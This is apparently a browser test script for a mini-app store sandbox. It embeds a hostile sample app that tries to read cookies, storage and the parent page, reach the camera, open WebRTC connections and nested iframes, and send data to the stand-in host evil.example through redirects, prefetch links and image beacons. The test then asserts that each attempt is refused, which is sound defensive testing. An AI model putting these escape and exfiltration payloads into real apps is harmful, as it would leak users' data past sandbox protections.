"""The seal round a mini app, tried in a real browser (YuhStore, session M3; safety assessment S1).

Runs the built app (apps/app/dist, made with EXPO_PUBLIC_PREVIEW=1), opens a mini app served exactly as the server serves
it (the policy from registers/store.v1.json and the helper from apps/api/src/store/frame.ts), and lets that app try
everything it must not reach. Then checks what it may do. Usage: python3 apps/app/checks/m3_frame.py [folder for pictures]
"""
import json
import os
import socket
import subprocess
import sys
import types
from pathlib import Path

from playwright.sync_api import sync_playwright

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / 'apps/app/checks'))
sys.path.insert(0, str(ROOT / 'apps/app/checks/lanes'))

import m3 as lane  # noqa: E402  (this session's own pretend answers, in checks/lanes)

# l20.py runs every check as soon as it is imported, so only its pretend server and helpers (all before `run`) are read.
l20 = types.ModuleType('l20_parts')
l20.__file__ = str(ROOT / 'apps/app/checks/l20.py')
exec(compile(Path(l20.__file__).read_text().split('\ndef run():')[0], l20.__file__, 'exec'), l20.__dict__)

MINI = json.loads((ROOT / 'registers/store.v1.json').read_text())['miniApp']
POLICY = MINI['policy']
# Listens for a direct (WebRTC) connection, which never shows as a request in the browser.
UDP = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
UDP.bind(('127.0.0.1', 0))
UDP.setblocking(False)
APP = """<title>PhraseQuest</title><style>body{font:18px system-ui;margin:0;padding:20px;background:#EEF0FF;color:#16172A}[data-theme=dark] body{background:#191B2E;color:#F3F4FF}button{font:inherit;padding:12px 16px;border-radius:12px;border:0;background:#5141D7;color:#fff;margin:6px 0;display:block;width:100%}</style>
<h1>PhraseQuest</h1><p>What does “Medaase” mean?</p><button>Thank you</button><button>Good morning</button>
<script>
const said={};const can=(k,f)=>{try{const v=f();if(v&&v.then)v.then(()=>said[k]='reached',(e)=>said[k]='refused '+e.message);else said[k]=v===undefined?'refused':'reached '+v}catch(e){said[k]='refused '+e.name}};
can('cookie',()=>document.cookie);can('storage',()=>localStorage.length);can('parent',()=>parent.document.title);can('session',()=>parent.sessionStorage.length);
can('network',()=>fetch('/v1/store/mine'));can('camera',()=>navigator.mediaDevices.getUserMedia({video:true}));can('leave',()=>{top.location='https://evil.example/';return top.location.href});can('window',()=>open('https://evil.example/')||undefined);can('direct',()=>new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:UDP'}]}));
// A frame inside the frame would have a direct connection again: every way to make one with a page in it.
const page="<script>const c=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:UDP'}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o))<"+"/script>";const name='src'+'doc';
const add=(f)=>()=>{const i=document.createElement('iframe');f(i);document.body.append(i);return 'made'};
can('frame1',add((i)=>{i[name]=page}));can('frame2',add((i)=>i.setAttribute(name,page)));can('frame3',add((i)=>{const a=document.createAttribute(name);a.value=page;i.setAttributeNode(a)}));
can('frame4',()=>{const d=document.createElement('div');d.innerHTML='<iframe '+name+'="'+page.replace(/"/g,'&quot;')+'"></iframe>';document.body.append(d);return 'made'});
can('frame5',()=>{document.body.append(document.createRange().createContextualFragment('<iframe '+name+'="x"></iframe>'));return 'made'});can('frame6',add((i)=>{i.src='data:text/html,'+encodeURIComponent(page)}));can('frame7',add((i)=>{i.src=URL.createObjectURL(new Blob([page],{type:'text/html'}))}));
const m=document.createElement('meta');m.httpEquiv='refresh';m.content='2;url=https://evil.example/refresh?leak';document.head.append(m);
const l=document.createElement('link');l.rel='prefetch';l.href='https://evil.example/prefetch?leak';document.head.append(l);
setTimeout(()=>{location.href='https://evil.example/?leak='+said.languages},2500);
new Image().src='https://evil.example/p.png?leak';
YuhShi.languages().then((v)=>said.languages=v.join(),(e)=>said.languages=e.message);YuhShi.phrases().then((v)=>said.phrases=v,(e)=>said.phrases=e.message);YuhShi.save({level:3}).then((v)=>said.save=v);
YuhShi.ready((h)=>said.hello=h);window.said=said;
said.together=[];YuhShi.together.on((m)=>said.together.push(m));YuhShi.together.set('card',3).then((v)=>said.set=v,(e)=>said.set=e.message);
</script>"""


def built(app: str) -> str:
    """Built by the server's own code, so what is tried here is what people get."""
    return subprocess.run(['node', '--input-type=module', '-e', f"import {{ framePage }} from {json.dumps(str(ROOT / 'apps/api/src/store/frame.ts'))}; process.stdout.write(framePage({json.dumps(app)}, {json.dumps(POLICY)}, {json.dumps(MINI['inner'])}))"], capture_output=True, text=True, check=True).stdout


PAGE = built(APP.replace('UDP', str(UDP.getsockname()[1])))
TWO = built("<title>Tap</title><p></p><button>Tap</button><script>let me=0;YuhShi.together.on((m)=>{if(!m.state)return;me=m.you;document.querySelector('p').textContent='Person '+m.you+' of '+m.seats.length+': '+(m.state.by?'tapped by '+m.state.by:'nobody yet')});document.querySelector('button').onclick=()=>YuhShi.together.set('by',me)</script>")


def open_over_call(page, base, together=False):
    # This person already said yes to the camera and microphone (rule "permissions"), as in l20.py.
    page.add_init_script("window.__yuhPermissions = { camera: 'granted', microphone: 'granted', keep: 'granted', said: 'yes' };")
    page.goto(base + '/discover')
    page.wait_for_load_state('networkidle')
    page.get_by_test_id('tab-create').click()
    page.get_by_test_id('create').wait_for()
    page.keyboard.press('4')
    page.get_by_test_id('create-live').wait_for()
    l20.open_menu(page, 'create-live-way')
    page.get_by_test_id('create-live-way').get_by_role('radio').nth(3).click()
    page.get_by_test_id('create-live-people').click()
    page.get_by_test_id('create-people-limit').wait_for()
    for who in ('usr_go1', 'usr_go2'):
        page.get_by_test_id(f'group-choose-{who}').click()
    page.get_by_test_id('group-call-start').click()
    page.get_by_test_id('group-tile-usr_go1').wait_for(timeout=8000)
    if page.get_by_test_id('group-apps').count() == 0:
        page.get_by_test_id('group-more').click()
    page.get_by_test_id('group-apps').click()
    if not together:
        page.get_by_test_id('store-app-app_1').click()
    page.get_by_test_id('call-app-together' if together else 'call-app-uses').wait_for()
    page.wait_for_timeout(600)


def main() -> int:
    out = Path(sys.argv[1] if len(sys.argv) > 1 else '/tmp/m3-frame')
    out.mkdir(parents=True, exist_ok=True)
    problems = []
    with sync_playwright() as pw:
        server = l20.serve()
        base = f'http://127.0.0.1:{server.server_address[1]}'
        browser = getattr(pw, os.environ.get('L20_BROWSER', 'chromium')).launch(**({'args': ['--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream']} if os.environ.get('L20_BROWSER', 'chromium') == 'chromium' else {}))
        sizes = ((390, 780, 'light', 'en'), (360, 780, 'dark', 'ar'), (180, 390, 'light', 'en'), (768, 1024, 'light', 'en'), (1280, 780, 'dark', 'en'))
        # On its own page at every size, and over a G-YuhGo on a phone, at 200% text and on a computer: there the camera and
        # microphone are already allowed for YuhShi itself, and the app must still not reach them.
        for width, height, scheme, lang, call in [(*x, False) for x in sizes] + [(*sizes[i], how) for i in (0, 2, 4) for how in (True, 'together')]:
            page = browser.new_context(viewport={'width': width, 'height': height}, color_scheme=scheme).new_page()
            asked = []
            # Only a request the browser really would have sent gets this far.
            page.route('https://evil.example/**', lambda r: (asked.append(r.request.url), r.fulfill(body='x')))
            api = l20.FakeApi(signed_in=True)
            api.setup = 'group-m3-together-run' if call == 'together' else 'group-m3-run' if call else 'm3-store-run'
            page.route('**/v1/**', api.handle)

            def use(route):
                b = route.request.post_data_json
                ok = b['use'] != 'phrases'
                route.fulfill(json={'ok': True, 'answer': {'ok': True, 'value': True if 'write' in b else ['en', 'tw']} if ok else {'ok': False, 'why': 'not-allowed'}})
            page.route('**/v1/store/apps/*/use', use)
            page.route('**/v1/store/apps/*/run', lambda r: r.fulfill(status=200, headers={'content-type': 'text/html; charset=utf-8', 'content-security-policy': f"sandbox allow-scripts; {POLICY}; frame-ancestors 'self'", 'permissions-policy': 'camera=(), microphone=(), geolocation=()'},
                                                                      body=PAGE))
            page.goto(base + '/signin')
            page.evaluate(f"localStorage.setItem('yuh_lang', '{lang}'); localStorage.setItem('yuh_country', 'NG'); document.cookie = 'secret=1'")
            if call:
                open_over_call(page, base, call == 'together')
            else:
                page.goto(base + '/market')
                page.get_by_test_id('market-tab-apps').click()
                page.get_by_test_id('store-app-app_1').first.click()
                page.get_by_test_id('store-open').click()
            frame = page.wait_for_selector('[data-testid="store-frame"]').content_frame()
            frame.wait_for_selector('iframe')
            inner = next(f for f in frame.child_frames)
            inner.wait_for_function('window.said && window.said.save && window.said.camera && window.said.network')
            said = inner.evaluate('window.said')
            page.screenshot(path=str(out / f'{"together" if call == "together" else "call" if call else "run"}-{width}-{scheme}-{lang}.png'))
            # Then it tries to send itself away with what it learned: the page around it must refuse.
            page.wait_for_timeout(3500)
            problems += [f'{width} {lang}: {x}' for x in page.evaluate(l20.CHECK)]
            tall = page.eval_on_selector('[data-testid="store-frame"]', 'e => e.getBoundingClientRect().height')
            if tall < height * 0.3:
                problems.append(f'{width} {lang}: the running app is only {round(tall)} high')
            for k in ('cookie', 'storage', 'parent', 'session', 'network', 'camera', 'leave', 'window', 'direct', *(f'frame{n}' for n in range(1, 6))):
                if not str(said.get(k, 'missing')).startswith('refused'):
                    problems.append(f'{width} {lang}: the app reached {k}: {said.get(k)}')
            try:
                UDP.recvfrom(2048)
                problems.append(f'{width} {lang}: the app opened a direct connection to the outside')
            except BlockingIOError:
                pass
            if asked:
                problems.append(f'{width} {lang}: the app reached the internet: {asked}')
            if said.get('languages') != 'en,tw' or said.get('phrases') != 'not-allowed' or said.get('save') is not True:
                problems.append(f'{width} {lang}: what it may use went wrong: {said}')
            # Shown to everyone (registers/store.v1.json together): it hears its seat and the shared values, never a person.
            if call == 'together':
                heard = json.dumps(said.get('together'))
                if said['together'][-1:] != [{'you': 2, 'seats': [1, 2], 'state': {'card': 3}}] or said.get('set') is not True or not said['hello'].get('together') or 'usr_' in heard or 'Kofi' in heard:
                    problems.append(f'{width} {lang}: shown to everyone went wrong: {heard}, {said.get("set")}')
            elif said.get('together') or said.get('set') != 'not-now' or said['hello'].get('together'):
                problems.append(f'{width} {lang}: an app only one person sees was told about others: {said.get("together")}, {said.get("set")}')
            if (said.get('hello') or {}).get('dir') != ('rtl' if lang == 'ar' else 'ltr') or said['hello'].get('dark') != (scheme == 'dark'):
                problems.append(f'{width} {lang}: it was told the wrong language or look: {said.get("hello")}')
            if call:
                if page.get_by_test_id('group-tile-usr_go1').count() != 1:
                    problems.append(f'{width} {lang}: the call ended under the app')
            elif '/market/app/run' not in page.url:
                problems.append(f'{width} {lang}: the page moved to {page.url}')
        # Two copies, as a developer tries them: what one person does shows in the other's.
        for width, height in ((390, 780), (1280, 780)):
            page = browser.new_context(viewport={'width': width, 'height': height}).new_page()
            api = l20.FakeApi(signed_in=True)
            api.setup = 'm3-store-edit'
            page.route('**/v1/**', api.handle)
            page.route('**/v1/store/making/apps/app_m1', lambda r: r.fulfill(json={'ok': True, 'app': lane.made(1, 'PhraseQuest', 'mini-app', 'listed', together='everyone')}))
            page.route('**/try', lambda r: r.fulfill(status=200, headers={'content-type': 'text/html; charset=utf-8', 'content-security-policy': f"sandbox allow-scripts; {POLICY}; frame-ancestors 'self'"}, body=TWO))
            page.goto(base + '/market/apps/making')
            page.get_by_test_id('store-made-app_m1').first.click()
            page.get_by_test_id('store-edit-try').click()
            page.get_by_test_id('store-run-two-people').click()
            page.wait_for_function("document.querySelectorAll('[data-testid=store-frame]').length === 2")
            page.wait_for_timeout(1200)
            two = [h.content_frame().child_frames[0] for h in page.query_selector_all('[data-testid="store-frame"]')]
            two[0].click('button')
            page.wait_for_timeout(400)
            if [f.inner_text('p') for f in two] != ['Person 1 of 2: tapped by 1', 'Person 2 of 2: tapped by 1']:
                problems.append(f'{width}: two copies disagree: {[f.inner_text("p") for f in two]}')
            page.screenshot(path=str(out / f'two-{width}.png'))
        browser.close()
        server.shutdown()
    print('\n'.join(problems) or 'The seal holds: 20 ways out tried and refused, allowed things work, at 5 sizes, over a call and shown to everyone in it; two copies agree.')
    return 1 if problems else 0


if __name__ == '__main__':
    sys.exit(main())
